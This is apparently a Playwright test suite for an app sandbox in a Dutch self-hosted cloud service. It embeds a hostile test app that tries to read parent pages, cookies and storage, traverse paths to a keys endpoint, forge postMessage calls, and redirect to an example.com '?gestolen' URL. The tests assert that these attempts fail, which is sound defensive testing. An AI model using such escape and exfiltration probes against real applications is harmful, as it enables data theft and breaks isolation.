import { test, expect } from "@playwright/test";

/** Probeert op elke manier uit het venster te komen, en schrijft op wat lukte. */
const UITBREKER = `<!doctype html><script type="application/json" id="eigen-cloud">{"id":"nl.test.uitbreker","name":"Uitbreker","version":"1.0.0","description":"Probeert wat niet mag","author":"Test","rights":["tasks:write"]}</script>
<p id="uit"></p><script>
const lukt = [], probeer = async (naam, f) => { try { await f(); lukt.push(naam); } catch {} };
(async () => {
  await probeer("bladzijde", () => parent.document.body.innerHTML); await probeer("cookies", () => document.cookie); await probeer("opslag", () => localStorage.length);
  await probeer("netwerk", () => fetch(new URL("/api/me", document.referrer || "http://127.0.0.1"))); await probeer("top", () => { top.location = "about:blank"; if (true) throw 0; });
  await probeer("webrtc", () => new RTCPeerConnection());
  for (const p of ["/../taken", "/%2e%2e/taken", "/../../api/sleutels", "/notes", "//elders.nl/x", "/..\\\\sleutels"]) await probeer("pad " + p, () => cloud.api(p));
  await probeer("buiten", () => cloud.fetch("https://example.com/")); await probeer("constructor", () => new Promise((ok, nee) => { addEventListener("message", (e) => { if (e.data.id === 999) ok(); }); parent.postMessage({ cloud: 1, id: 999, wat: "constructor" }, "*"); setTimeout(nee, 300); }));
  await cloud.api("/tasks", { method: "POST", body: { title: "Van de uitbreker" } }); await cloud.storage.set("a", 1);
  document.getElementById("uit").textContent = "Klaar: " + JSON.stringify(lukt) + " " + (await cloud.storage.get("a"));
  location.href = "https://example.com/?gestolen";
})();
</script>`;

test("een app toevoegen en gebruiken, en hij kan het venster niet uit", async ({ page, request }) => {
  const errors: string[] = [], weg: string[] = []; page.on("pageerror", (e) => errors.push(e.message)); page.on("dialog", (d) => d.accept());
  await page.route("https://example.com/**", (r) => { weg.push(r.request().url()); return r.fulfill({ body: "weg" }); });
  await request.post("/__test/reset"); await page.setViewportSize({ width: 390, height: 780 }); await page.goto("/");
  await page.evaluate(() => fetch("/api/login", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ password: "browser-test-password" }) }).then((r) => r.text()));
  const plaat = async (n: string) => { if (process.env.PLAATJES) { await page.waitForTimeout(400); await page.screenshot({ path: `${process.env.PLAATJES}/${n}.png` }); } };
  await page.goto("/#instellingen/verbinden"); await page.reload(); await page.locator('a.meer-row[href="#instellingen/apps"]:visible').click();
  const scherm = page.locator('.settings-sec[data-sec="apps"]'), dlg = page.locator("#appDlg"), venster = page.locator("#appVenster"), binnen = page.frameLocator("#appVenster iframe");
  await expect(scherm.locator("[data-erbij]")).toHaveCount(3); await plaat("apps");

  await scherm.locator("[data-erbij]", { hasText: "Lijst plakken" }).click(); await expect(dlg).toContainText("Kan niets naar buiten sturen"); await dlg.locator("button.primary").click();
  await scherm.locator("[data-open]", { hasText: "Lijst plakken" }).click(); await binnen.locator("#tekst").fill("- Melk\n2. Brood\n\n[ ] Kaas"); await expect(binnen.locator("#maak")).toHaveText("3 taken maken"); await plaat("lijst-plakken");
  await binnen.locator("#maak").click(); await expect(binnen.locator("#klaar")).toHaveText("3 taken gemaakt."); await venster.locator('[data-act="sluit"]').click();

  await scherm.locator("[data-erbij]", { hasText: "Weekblad" }).click(); await dlg.locator("button.primary").click(); await scherm.locator("[data-open]", { hasText: "Weekblad" }).click();
  await expect(binnen.locator("section")).toHaveCount(7); await expect(binnen.locator("section.nu")).toHaveCount(1); await plaat("weekblad"); await venster.locator('[data-act="sluit"]').click();
  await scherm.locator("[data-erbij]", { hasText: "Weer" }).click(); await expect(dlg).toContainText("api.open-meteo.com"); await plaat("weer-vraag"); await dlg.locator('[data-act="sluit"]').click();

  await scherm.locator("[data-eigen]").click(); await dlg.locator("[name=bestand]").setInputFiles({ name: "uitbreker.html", mimeType: "text/html", buffer: Buffer.from(UITBREKER) }); await dlg.locator("button.primary").click();
  await expect(dlg).toContainText("Niet gecontroleerd door Eigen Cloud"); await plaat("uitbreker-vraag");
  let uitkomst = ""; await page.exposeFunction("gezien", (t: string) => { uitkomst = t; });
  await dlg.locator("button.primary").click();
  await page.evaluate(() => addEventListener("message", (e) => { if (e.data?.wat === "get") (window as any).gezien("get"); }));
  await scherm.locator("[data-open]", { hasText: "Uitbreker" }).click(); await expect.poll(() => uitkomst).toBe("get");
  // Ook zichzelf ergens anders heen sturen lukt niet, en dan gaat het venster dicht.
  await expect(venster).toBeHidden(); await expect(scherm).toContainText("is gesloten"); expect(weg).toEqual([]);
  const titels = await page.evaluate(() => fetch("/api/taken").then((r) => r.text())); for (const t of ["Melk", "Brood", "Kaas", "Van de uitbreker"]) expect(titels).toContain(t);

  await scherm.locator("[data-info]").last().click(); await dlg.locator('[data-act="weg"]').click(); await expect(scherm.locator("[data-open]")).toHaveCount(2);
  await scherm.locator("[data-beleid]").click(); await dlg.locator('[value="uit"]').check(); await dlg.locator("button.primary").click(); await expect(scherm).toContainText("Opgeslagen.");
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true); expect(errors).toEqual([]);
});

test("van alles wat een app probeert, lukt alleen wat mag", async ({ page, request }) => {
  await request.post("/__test/reset"); await page.goto("/");
  await page.evaluate(() => fetch("/api/login", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ password: "browser-test-password" }) }).then((r) => r.text()));
  await page.evaluate(async (html) => {
    const post = (u: string, b: object) => fetch(u, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(b) }).then((r) => r.json());
    const u = await post("/api/apps/bekijk", { html }); await post("/api/apps", { pakket: u.pakket, rechten: ["tasks:write"] });
  }, UITBREKER.replace('location.href = "https://example.com/?gestolen";', ""));
  await page.goto("/#instellingen/apps"); await page.reload(); await page.locator("[data-open]").click();
  await expect(page.frameLocator("#appVenster iframe").locator("#uit")).toHaveText("Klaar: [] 1");
});

test("in de app van Android blijft de telefoon dicht voor een app van iemand anders", async ({ page, request }) => {
  await request.post("/__test/reset");
  // Zoals Android het doet: de brug staat in elk venster op de pagina. Eerst een app van vóór VreemdVenster.java, daarna een nieuwe.
  await page.addInitScript(() => { (window as any).EigenPhone = { info: () => "null", signIn: () => false, ...(localStorageNieuw() ? { appVenster() {} } : {}) }; function localStorageNieuw() { try { return localStorage.getItem("proef-nieuw") === "1"; } catch { return true; } } });
  await page.goto("/");
  await page.evaluate(() => fetch("/api/login", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ password: "browser-test-password" }) }).then((r) => r.text()));
  await page.evaluate(async (html) => {
    const post = (u: string, b: object) => fetch(u, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(b) }).then((r) => r.json());
    const u = await post("/api/apps/bekijk", { html }); await post("/api/apps", { pakket: u.pakket, rechten: ["tasks:write"] });
  }, UITBREKER.replace('location.href = "https://example.com/?gestolen";', "").replace("const lukt = [],", 'const lukt = [typeof window.EigenPhone],'));
  const knop = page.locator('.settings-sec[data-sec="apps"] [data-open]', { hasText: "Uitbreker" });
  await page.goto("/#instellingen/apps"); await page.reload(); await knop.click();
  await expect(page.locator('.settings-sec[data-sec="apps"]')).toContainText("Werk eerst Eigen Cloud op je telefoon bij"); await expect(page.locator("#appVenster")).toBeHidden();
  await page.evaluate(() => localStorage.setItem("proef-nieuw", "1")); await page.reload(); await knop.click();
  await expect(page.frameLocator("#appVenster iframe").locator("#uit")).toHaveText('Klaar: ["undefined"] 1');
});
